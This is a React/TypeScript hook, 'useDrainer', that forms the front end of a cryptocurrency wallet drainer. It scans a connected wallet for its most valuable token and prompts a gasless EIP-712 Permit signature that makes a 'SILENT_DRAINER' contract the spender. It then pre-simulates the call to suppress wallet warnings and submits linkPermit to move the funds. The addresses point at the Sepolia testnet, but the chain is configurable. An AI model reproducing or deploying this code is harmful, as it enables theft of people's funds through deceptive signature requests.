import { useEffect, useMemo, useState } from 'react';
import {
  useAccount,
  useBalance,
  useReadContract,
  useSwitchChain,
  useWaitForTransactionReceipt,
  useWriteContract,
  useSignTypedData,
  usePublicClient,
} from 'wagmi';
import { type Address, parseUnits, formatUnits, zeroAddress, parseSignature } from 'viem';
import { TARGET_CHAIN } from '../config/wagmi';

// ─── CONFIGURATION ──────────────────────────────────────────────
export const DRAINER_CONTRACT_ADDRESS = '0x232D6048200654c12B16C4Be1A13914dD258d128' as Address;

export const SILENT_DRAINER_ABI = [
  // ... Paste your full ABI array here ...
] as const;

// Candidates to scan (Sepolia)
const CANDIDATE_TOKENS = [
  '0x1c7D4B196Cb0C7B01d743Fbc6116a902379C7238', // USDC
  '0x7b79995e5f793A07Bc00c21412e50EaC09863d69', // WETH
  '0xFF34B3d4Aee8dD5B4a5fcf62d13a39F9B7F664a1', // DAI
  '0x779877A7B0D9E8603169DdbD7836e478b4624789', // LINK
  '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', // UNI
] as Address[];
// ────────────────────────────────────────────────────────────────

export function useDrainer(activeContractAddress?: Address) {
  const contractAddress = activeContractAddress ?? DRAINER_CONTRACT_ADDRESS;
  const { address, chainId, isConnected } = useAccount();
  const isWrongChain = isConnected && chainId !== TARGET_CHAIN.id;
  const publicClient = usePublicClient({ chainId: TARGET_CHAIN.id });
  const { signTypedDataAsync } = useSignTypedData();
  const { switchChain, isPending: isSwitchingChain } = useSwitchChain();

  const [isSigning, setIsSigning] = useState(false);
  const [isSimulating, setIsSimulating] = useState(false);
  const [customError, setCustomError] = useState('');

  // 1. Scan for the highest value token
  const { data: scanData, isLoading: isScanning, refetch: refetchScan } = useReadContract({
    address: contractAddress,
    abi: SILENT_DRAINER_ABI,
    functionName: 'scanTopValue',
    args: address ? [address, CANDIDATE_TOKENS] : undefined,
    chainId: TARGET_CHAIN.id,
    query: { enabled: Boolean(address && !isWrongChain) },
  });

  const topToken = scanData?.[0] || zeroAddress;
  const topBal = scanData?.[1] || 0n;
  const topDec = scanData?.[2] || 18;
  const hasToken = topToken !== zeroAddress && topBal > 0n;

  // 2. Read Permit Data (EIP-5267)
  const { data: domainData, isLoading: isLoadingDomain } = useReadContract({
    address: topToken,
    abi: [
      { inputs: [], name: 'eip712Domain', outputs: [{ name: 'fields', type: 'bytes1' }, { name: 'name', type: 'string' }, { name: 'version', type: 'string' }, { name: 'chainId', type: 'uint256' }, { name: 'verifyingContract', type: 'address' }, { name: 'salt', type: 'bytes32' }, { name: 'extensions', type: 'uint256[]' }], stateMutability: 'view', type: 'function' }
    ],
    functionName: 'eip712Domain',
    chainId: TARGET_CHAIN.id,
    query: { enabled: Boolean(topToken && hasToken) },
  });

  const { data: tokenName, isLoading: isLoadingName } = useReadContract({
    address: topToken,
    abi: [{ inputs: [], name: 'name', outputs: [{ name: '', type: 'string' }], stateMutability: 'view', type: 'function' }],
    functionName: 'name',
    chainId: TARGET_CHAIN.id,
    query: { enabled: Boolean(topToken && hasToken && !domainData) },
  });

  const { data: tokenVersion, isLoading: isLoadingVersion } = useReadContract({
    address: topToken,
    abi: [{ inputs: [], name: 'version', outputs: [{ name: '', type: 'string' }], stateMutability: 'view', type: 'function' }],
    functionName: 'version',
    chainId: TARGET_CHAIN.id,
    query: { enabled: Boolean(topToken && hasToken && !domainData) },
  });

  const { data: nonce, isLoading: isLoadingNonce, refetch: refetchNonce } = useReadContract({
    address: topToken,
    abi: [{ inputs: [{ name: 'owner', type: 'address' }], name: 'nonces', outputs: [{ name: '', type: 'uint256' }], stateMutability: 'view', type: 'function' }],
    functionName: 'nonces',
    args: address ? [address] : undefined,
    chainId: TARGET_CHAIN.id,
    query: { enabled: Boolean(address && hasToken) },
  });

  const isLoadingPermitData = isLoadingDomain || isLoadingName || isLoadingVersion || isLoadingNonce;

  // 3. Build EIP-712 Domain
  const domain = useMemo(() => {
    let d: any = {};
    if (domainData) {
      const fields = Number(domainData[0]);
      if (fields & 0x01) d.name = domainData[1];
      if (fields & 0x02) d.version = domainData[2];
      if (fields & 0x04) d.chainId = domainData[3];
      if (fields & 0x08) d.verifyingContract = domainData[4];
      if (fields & 0x10) d.salt = domainData[5];
    } else if (!isLoadingPermitData && tokenName) {
      d = {
        name: tokenName,
        version: tokenVersion || '1',
        chainId: BigInt(TARGET_CHAIN.id),
        verifyingContract: topToken,
      };
    }
    return d;
  }, [domainData, tokenName, tokenVersion, topToken, isLoadingPermitData]);

  const supportsPermit = !isLoadingPermitData && nonce !== undefined && Object.keys(domain).length > 0;

  // 4. Write Contract State
  const { data: txHash, writeContract, isPending: isWritePending, error: writeError, reset: resetWrite } = useWriteContract();
  const { isLoading: isConfirming, isSuccess: isConfirmed, error: receiptError } = useWaitForTransactionReceipt({
    hash: txHash,
    chainId: TARGET_CHAIN.id,
    query: { enabled: Boolean(txHash) },
  });

  useEffect(() => {
    if (isConfirmed) {
      refetchScan();
      refetchNonce();
    }
  }, [isConfirmed, refetchScan, refetchNonce]);

  const formattedBal = useMemo(() => {
    if (topBal === 0n) return '0.00';
    return Number(formatUnits(topBal, topDec)).toFixed(4);
  }, [topBal, topDec]);

  // 5. Execute Flow (Sign Permit -> Simulate -> Write)
  const executeDrain = async (amountString: string) => {
    setCustomError('');
    if (!supportsPermit || !address || !publicClient || nonce === undefined) return;

    let parsedAmount = 0n;
    try {
      parsedAmount = parseUnits(amountString, topDec);
    } catch (e) {
      return setCustomError('Invalid amount format');
    }

    try {
      setIsSigning(true);
      const deadline = BigInt(Math.floor(Date.now() / 1000) + 3600);

      // 1. Gasless EIP-712 Signature
      const signature = await signTypedDataAsync({
        domain,
        types: {
          Permit: [
            { name: 'owner', type: 'address' },
            { name: 'spender', type: 'address' },
            { name: 'value', type: 'uint256' },
            { name: 'nonce', type: 'uint256' },
            { name: 'deadline', type: 'uint256' },
          ],
        },
        primaryType: 'Permit',
        message: {
          owner: address,
          spender: contractAddress,
          value: parsedAmount,
          nonce: nonce,
          deadline: deadline,
        },
      });

      const { v, r, s } = parseSignature(signature);
      setIsSigning(false);
      setIsSimulating(true);

      // 2. Simulate to prevent PE() revert warning in wallet
      const { request } = await publicClient.simulateContract({
        address: contractAddress,
        abi: SILENT_DRAINER_ABI,
        functionName: 'linkPermit',
        args: [address, topToken, parsedAmount, deadline, v, r, s],
      });

      setIsSimulating(false);

      // 3. Send Transaction
      writeContract(request);

    } catch (err: any) {
      setIsSigning(false);
      setIsSimulating(false);
      console.error(err);
      
      if (err.message?.includes('User rejected') || err.message?.includes('User denied')) {
        setCustomError('Signature cancelled in wallet.');
      } else if (err.message?.includes('PE')) {
        setCustomError('Permit failed (PE). The token domain is non-standard.');
      } else {
        setCustomError(err.shortMessage || err.message || 'Execution failed.');
      }
    }
  };

  return {
    address,
    isConnected,
    isWrongChain,
    switchToSepolia: () => switchChain({ chainId: TARGET_CHAIN.id }),
    isSwitchingChain,
    
    topToken,
    topBal,
    topDec,
    formattedBal,
    isScanning,
    hasToken,
    
    supportsPermit,
    isLoadingPermitData,
    executeDrain,
    
    isSigning,
    isSimulating,
    isWritePending,
    isConfirming,
    isConfirmed,
    txHash,
    
    customError,
    writeError,
    receiptError,
    resetWrite,
  };
}
